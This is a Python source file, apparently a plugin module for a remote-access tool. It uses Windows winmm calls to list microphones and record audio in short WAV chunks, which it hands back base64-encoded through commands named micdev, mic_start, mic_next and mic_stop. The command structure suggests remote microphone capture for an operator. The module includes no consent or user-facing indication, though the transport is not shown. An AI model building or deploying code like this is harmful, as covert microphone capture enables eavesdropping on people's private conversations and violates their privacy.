import ctypes, ctypes.wintypes as wt, os, struct, threading, time
from collections import deque
from core.proto import b64

NAME = "audio"

_winmm = ctypes.windll.winmm
_winmm.waveInGetNumDevs.restype = ctypes.c_uint
_winmm.waveInGetDevCapsW.argtypes = [ctypes.c_uint, ctypes.c_void_p, ctypes.c_uint]
_winmm.waveInGetDevCapsW.restype = ctypes.c_uint


class WAVEINCAPSW(ctypes.Structure):
    _fields_ = [
        ("wMid", wt.WORD), ("wPid", wt.WORD), ("vDriverVersion", wt.UINT),
        ("szPname", wt.WCHAR * 32), ("dwFormats", wt.DWORD),
        ("wChannels", wt.WORD), ("wReserved1", wt.WORD),
    ]


class WAVEFORMATEX(ctypes.Structure):
    _fields_ = [
        ("wFormatTag", wt.WORD), ("nChannels", wt.WORD), ("nSamplesPerSec", wt.DWORD),
        ("nAvgBytesPerSec", wt.DWORD), ("nBlockAlign", wt.WORD),
        ("wBitsPerSample", wt.WORD), ("cbSize", wt.WORD),
    ]


class WAVEHDR(ctypes.Structure):
    _fields_ = [
        ("lpData", ctypes.c_void_p), ("dwBufferLength", wt.DWORD),
        ("dwBytesRecorded", wt.DWORD), ("dwUser", ctypes.c_size_t),
        ("dwFlags", wt.DWORD), ("dwLoops", wt.DWORD),
        ("lpNext", ctypes.c_void_p), ("reserved", ctypes.c_size_t),
    ]


def _devices():
    out = []
    try:
        n = _winmm.waveInGetNumDevs()
    except Exception:
        return out
    for i in range(n):
        caps = WAVEINCAPSW()
        try:
            if _winmm.waveInGetDevCapsW(i, ctypes.byref(caps), ctypes.sizeof(caps)) == 0:
                out.append((i, caps.szPname.strip() or f"Microphone {i}"))
        except Exception:
            pass
    return out


def devices(args=None):
    devs = _devices()
    if not devs:
        return "[~] no capture devices found"
    return "\n".join(f"{i}  {name}" for i, name in devs)


RATE = 16000
BITS = 16
CHANNELS = 1
CHUNK_SEC = 0.6
CHUNK_BYTES = int(RATE * CHANNELS * BITS / 8 * CHUNK_SEC)
NBUFS = 4
_WHDR_DONE = 0x00000001

_M = {"running": False, "dev": 0, "q": deque(maxlen=24), "tid": None, "err": None, "cond": threading.Condition()}

_winmm.waveInOpen.argtypes = [ctypes.POINTER(ctypes.c_void_p), ctypes.c_uint, ctypes.POINTER(WAVEFORMATEX), ctypes.c_size_t, ctypes.c_size_t, ctypes.c_uint]
_winmm.waveInOpen.restype = ctypes.c_uint
_winmm.waveInPrepareHeader.argtypes = [ctypes.c_void_p, ctypes.POINTER(WAVEHDR), ctypes.c_uint]
_winmm.waveInAddBuffer.argtypes = [ctypes.c_void_p, ctypes.POINTER(WAVEHDR), ctypes.c_uint]
_winmm.waveInStart.argtypes = [ctypes.c_void_p]
_winmm.waveInStop.argtypes = [ctypes.c_void_p]
_winmm.waveInReset.argtypes = [ctypes.c_void_p]
_winmm.waveInClose.argtypes = [ctypes.c_void_p]
_winmm.waveInUnprepareHeader.argtypes = [ctypes.c_void_p, ctypes.POINTER(WAVEHDR), ctypes.c_uint]


def _wav_header(data_len, rate=RATE):
    hdr = struct.pack("<4sI4s4sIHHIIHH4sI",
                      b"RIFF", 36 + data_len, b"WAVE", b"fmt ", 16,
                      1, CHANNELS, rate, rate * CHANNELS * BITS // 8,
                      CHANNELS * BITS // 8, BITS, b"data", data_len)
    return hdr


def _set_err(msg):
    _M["err"] = msg
    _M["running"] = False
    with _M["cond"]:
        _M["cond"].notify_all()


def _record_loop(dev):
    h = ctypes.c_void_p()
    rate = RATE
    rc = -1
    for try_rate in (16000, 48000, 44100, 8000):
        fmt = WAVEFORMATEX(1, CHANNELS, try_rate, try_rate * CHANNELS * BITS // 8,
                           CHANNELS * BITS // 8, BITS, 0)
        rc = _winmm.waveInOpen(ctypes.byref(h), dev, ctypes.byref(fmt), 0, 0, 0)
        if rc == 0:
            rate = try_rate
            break
    if rc != 0:
        _set_err(f"waveInOpen failed ({rc})")
        return
    chunk_bytes = int(rate * CHANNELS * BITS / 8 * CHUNK_SEC)
    bufs, hdrs = [], []
    try:
        for _ in range(NBUFS):
            buf = ctypes.create_string_buffer(chunk_bytes)
            hdr = WAVEHDR()
            hdr.lpData = ctypes.cast(buf, ctypes.c_void_p)
            hdr.dwBufferLength = chunk_bytes
            if _winmm.waveInPrepareHeader(h, ctypes.byref(hdr), ctypes.sizeof(hdr)) != 0:
                raise RuntimeError("waveInPrepareHeader failed")
            bufs.append(buf)
            hdrs.append(hdr)
        for hdr in hdrs:
            if _winmm.waveInAddBuffer(h, ctypes.byref(hdr), ctypes.sizeof(hdr)) != 0:
                raise RuntimeError("waveInAddBuffer failed")
        if _winmm.waveInStart(h) != 0:
            raise RuntimeError("waveInStart failed")
        while _M["running"]:
            for i, hdr in enumerate(hdrs):
                if not (hdr.dwFlags & _WHDR_DONE):
                    continue
                got = min(int(hdr.dwBytesRecorded), chunk_bytes)
                if got > 0:
                    raw = bufs[i].raw[:got]
                    wav = _wav_header(len(raw), rate) + raw
                    with _M["cond"]:
                        _M["q"].append(wav)
                        _M["cond"].notify_all()
                if not _M["running"]:
                    break
                _winmm.waveInUnprepareHeader(h, ctypes.byref(hdr), ctypes.sizeof(hdr))
                hdr.dwFlags = 0
                hdr.dwBytesRecorded = 0
                hdr.lpData = ctypes.cast(bufs[i], ctypes.c_void_p)
                hdr.dwBufferLength = chunk_bytes
                if _winmm.waveInPrepareHeader(h, ctypes.byref(hdr), ctypes.sizeof(hdr)) != 0:
                    raise RuntimeError("waveInPrepareHeader failed")
                if _winmm.waveInAddBuffer(h, ctypes.byref(hdr), ctypes.sizeof(hdr)) != 0:
                    raise RuntimeError("waveInAddBuffer failed")
            time.sleep(0.01)
    except Exception as e:
        _set_err(str(e))
    finally:
        try:
            _winmm.waveInStop(h)
        except Exception:
            pass
        try:
            _winmm.waveInReset(h)
        except Exception:
            pass
        for hdr in hdrs:
            try:
                _winmm.waveInUnprepareHeader(h, ctypes.byref(hdr), ctypes.sizeof(hdr))
            except Exception:
                pass
        try:
            _winmm.waveInClose(h)
        except Exception:
            pass
        _M["running"] = False
        with _M["cond"]:
            _M["cond"].notify_all()


def stream_start(args=None):
    try:
        dev = int(args[0]) if args else 0
    except Exception:
        dev = 0
    with _M["cond"]:
        _M["running"] = False
        _M["cond"].notify_all()
    tid = _M.get("tid")
    if tid and tid.is_alive() and tid is not threading.current_thread():
        tid.join(timeout=2)
    with _M["cond"]:
        _M["q"].clear()
        _M["err"] = None
        _M["dev"] = dev
        _M["running"] = True
    _M["tid"] = threading.Thread(target=_record_loop, args=(dev,), daemon=True)
    _M["tid"].start()
    deadline = time.time() + 2.5
    while time.time() < deadline:
        if _M["err"]:
            return {"ok": False, "error": _M["err"]}
        if _M["q"]:
            break
        time.sleep(0.05)
    if _M["err"]:
        return {"ok": False, "error": _M["err"]}
    return {"ok": True, "output": f"streaming device {dev}"}


def stream_next(args=None):
    deadline = time.time() + 4.0
    with _M["cond"]:
        while not _M["q"] and _M["running"] and not _M["err"] and time.time() < deadline:
            _M["cond"].wait(timeout=0.2)
        if _M["q"]:
            wav = _M["q"].popleft()
            return {"ok": True, "name": "mic_chunk.wav", "size": len(wav), "data": b64(wav)}
        if _M["err"]:
            return {"ok": False, "error": _M["err"]}
    return {"ok": False, "error": "no audio"}


def stream_stop(args=None):
    with _M["cond"]:
        _M["running"] = False
        _M["cond"].notify_all()
    tid = _M.get("tid")
    if tid and tid.is_alive() and tid is not threading.current_thread():
        tid.join(timeout=1.5)
    return {"ok": True, "output": "stopped"}


COMMANDS = {"micdev": devices, "mic_start": stream_start,
            "mic_next": stream_next, "mic_stop": stream_stop}
